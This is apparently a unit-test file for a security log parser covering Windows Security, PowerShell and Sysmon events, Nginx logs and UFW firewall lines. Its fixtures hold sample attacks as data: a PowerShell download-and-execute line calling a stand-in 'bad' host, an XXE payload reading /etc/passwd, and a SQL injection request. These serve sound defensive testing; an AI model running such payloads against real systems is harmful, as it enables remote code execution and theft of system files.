"""
Unit tests for newly added log parsers:
- WindowsEventParser (Security 4624/4625/4688/4720, PowerShell 4104, Sysmon 1/3/11, JSON, XXE guard)
- NginxLogParser (access & error logs)
- LinuxFirewallParser (UFW BLOCK/ALLOW, raw iptables, syslog fallthrough)
"""

from __future__ import annotations

from datetime import datetime, timezone

import server.src.parsers  # noqa: F401
from server.src.common.schemas import EventOutcome, ParseStatus
from server.src.parsers.base import parse


def _meta(uid: str = "u" * 40, path: str = "/var/log/test.log") -> dict:
    now = datetime(2026, 11, 24, 10, 0, 0, tzinfo=timezone.utc)
    return {
        "event_uid": uid,
        "collected_at": now,
        "received_at": now,
        "agent": {
            "id": "agent-test",
            "hostname": "lab-host",
            "version": "0.1.0",
            "timezone": "Asia/Ho_Chi_Minh",
        },
        "file": {"path": path, "device": 1, "inode": 2, "stream_id": "s1", "offset": 0},
        "default_timezone": "Asia/Ho_Chi_Minh",
        "future_tolerance_seconds": 300,
    }


def test_windows_event_security_4625_and_4688():
    xml_4625 = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        '<System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4625</EventID>'
        '<TimeCreated SystemTime="2026-11-24T09:59:55.1234567Z"/><EventRecordID>4201</EventRecordID>'
        '<Channel>Security</Channel><Computer>WIN-SRV01</Computer></System>'
        '<EventData><Data Name="TargetUserName">Administrator</Data><Data Name="LogonType">3</Data>'
        '<Data Name="IpAddress">203.0.113.88</Data><Data Name="IpPort">55123</Data>'
        '<Data Name="SubStatus">0xC000006A</Data></EventData></Event>'
    )
    ev = parse("winevent", xml_4625, _meta(path="winevt://Security"))
    assert ev.asp.parse_status == ParseStatus.OK
    assert ev.event.dataset == "windows.security"
    assert ev.event.action == "win_logon_failed"
    assert ev.event.outcome == EventOutcome.FAILURE
    assert ev.source is not None and ev.source.ip == "203.0.113.88" and ev.source.port == 55123
    assert ev.user is not None and ev.user.name == "Administrator"
    assert ev.winlog is not None and ev.winlog.event_id == 4625 and ev.winlog.record_id == 4201
    assert ev.winlog.logon_type == "3"

    xml_4688 = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        '<System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID>'
        '<TimeCreated SystemTime="2026-11-24T09:59:56.000000Z"/><EventRecordID>4202</EventRecordID>'
        '<Channel>Security</Channel><Computer>WIN-SRV01</Computer></System>'
        '<EventData><Data Name="SubjectUserName">alice</Data>'
        '<Data Name="NewProcessName">C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe</Data>'
        '<Data Name="CommandLine">powershell.exe -EncodedCommand ZQBjAGgAbwA=</Data></EventData></Event>'
    )
    ev2 = parse("winevent", xml_4688, _meta(path="winevt://Security"))
    assert ev2.asp.parse_status == ParseStatus.OK
    assert ev2.event.action == "win_process_created"
    assert ev2.process is not None and ev2.process.name == "powershell.exe"
    assert "EncodedCommand" in (ev2.process.args or "")
    assert ev2.file is not None and ev2.file.name == "powershell.exe"


def test_windows_powershell_4104_sysmon_3_and_xxe_rejected():
    xml_ps = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        '<System><Provider Name="Microsoft-Windows-PowerShell"/><EventID>4104</EventID>'
        '<TimeCreated SystemTime="2026-11-24T09:59:58Z"/><EventRecordID>101</EventRecordID>'
        '<Channel>Microsoft-Windows-PowerShell/Operational</Channel></System>'
        '<EventData><Data Name="ScriptBlockText">IEX (New-Object Net.WebClient).DownloadString("http://bad/a.ps1")</Data></EventData></Event>'
    )
    ev_ps = parse("winevent", xml_ps, _meta(path="winevt://Microsoft-Windows-PowerShell/Operational"))
    assert ev_ps.event.dataset == "windows.powershell"
    assert ev_ps.event.action == "powershell_script_block"
    assert "DownloadString" in (ev_ps.process.args if ev_ps.process else "")

    json_sysmon = (
        '{"EventID":3,"Channel":"Microsoft-Windows-Sysmon/Operational","EventRecordID":77,'
        '"TimeCreated":"2026-11-24T09:59:59Z","EventData":{"Image":"C:\\\\tmp\\\\beacon.exe",'
        '"SourceIp":"10.0.0.5","SourcePort":"51100","DestinationIp":"198.51.100.7","DestinationPort":"4444",'
        '"Protocol":"tcp","Initiated":"true"}}'
    )
    ev_sys = parse("winevent", json_sysmon, _meta(path="winevt://Sysmon"))
    assert ev_sys.event.dataset == "windows.sysmon"
    assert ev_sys.event.action == "sysmon_network_connect"
    assert ev_sys.destination is not None and ev_sys.destination.ip == "198.51.100.7" and ev_sys.destination.port == 4444
    assert ev_sys.network is not None and ev_sys.network.transport == "tcp" and ev_sys.network.direction == "outbound"

    xxe_payload = '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><Event><System><EventID>4625</EventID></System></Event>'
    ev_xxe = parse("winevent", xxe_payload, _meta(path="winevt://Security"))
    assert ev_xxe.asp.parse_status == ParseStatus.UNPARSED


def test_nginx_access_and_error_logs():
    access_line = '198.51.100.66 - - [24/Nov/2026:09:55:00 +0000] "GET /api/item?id=1%20UNION%20SELECT%201 HTTP/1.1" 200 1024 "-" "sqlmap/1.7"'
    ev_acc = parse("nginx", access_line, _meta(path="/var/log/nginx/access.log"))
    assert ev_acc.asp.parse_status == ParseStatus.OK
    assert ev_acc.event.dataset == "nginx.access"
    assert ev_acc.source is not None and ev_acc.source.ip == "198.51.100.66"
    assert ev_acc.http is not None and ev_acc.http.response.status_code == 200
    assert ev_acc.url is not None and "UNION" in (ev_acc.url.original or "")

    error_line = '2026/11/24 16:55:00 [error] 1234#1234: *56 open() "/var/www/.env" failed (2: No such file), client: 203.0.113.5, server: app.local, request: "GET /.env HTTP/1.1"'
    ev_err = parse("nginx", error_line, _meta(path="/var/log/nginx/error.log"))
    assert ev_err.asp.parse_status == ParseStatus.OK
    assert ev_err.event.dataset == "nginx.error"
    assert ev_err.event.action == "nginx_error"
    assert ev_err.event.outcome == EventOutcome.FAILURE
    assert ev_err.source is not None and ev_err.source.ip == "203.0.113.5"
    assert ev_err.url is not None and ev_err.url.original == "/.env"


def test_linux_firewall_ufw_and_syslog_fallthrough():
    ufw_line = "Nov 24 16:50:00 fw-01 kernel: [12345.67] [UFW BLOCK] IN=eth0 OUT= MAC=00 SRC=203.0.113.200 DST=10.0.0.15 LEN=44 PROTO=TCP SPT=51234 DPT=22 WINDOW=1024 SYN"
    ev_fw = parse("firewall", ufw_line, _meta(path="/var/log/ufw.log"))
    assert ev_fw.asp.parse_status == ParseStatus.OK
    assert ev_fw.event.dataset == "linux.firewall"
    assert ev_fw.event.action == "firewall_block"
    assert ev_fw.event.outcome == EventOutcome.FAILURE
    assert ev_fw.source is not None and ev_fw.source.ip == "203.0.113.200" and ev_fw.source.port == 51234
    assert ev_fw.destination is not None and ev_fw.destination.ip == "10.0.0.15" and ev_fw.destination.port == 22
    assert ev_fw.network is not None and ev_fw.network.transport == "tcp" and ev_fw.network.direction == "inbound"

    # Embedded UFW in syslog stream is also parsed as firewall
    ev_fw_syslog = parse("syslog", ufw_line, _meta(path="/var/log/syslog"))
    assert ev_fw_syslog.event.dataset == "linux.firewall"
    assert ev_fw_syslog.event.action == "firewall_block"

    # Normal syslog line falls through cleanly to GenericSyslogParser
    normal_syslog = "Nov 24 16:50:05 web-01 systemd[1]: Started Daily apt download activities."
    ev_sys = parse("syslog", normal_syslog, _meta(path="/var/log/syslog"))
    assert ev_sys.asp.parse_status == ParseStatus.OK
    assert ev_sys.event.dataset == "linux.syslog"
    assert ev_sys.event.action == "syslog_message"
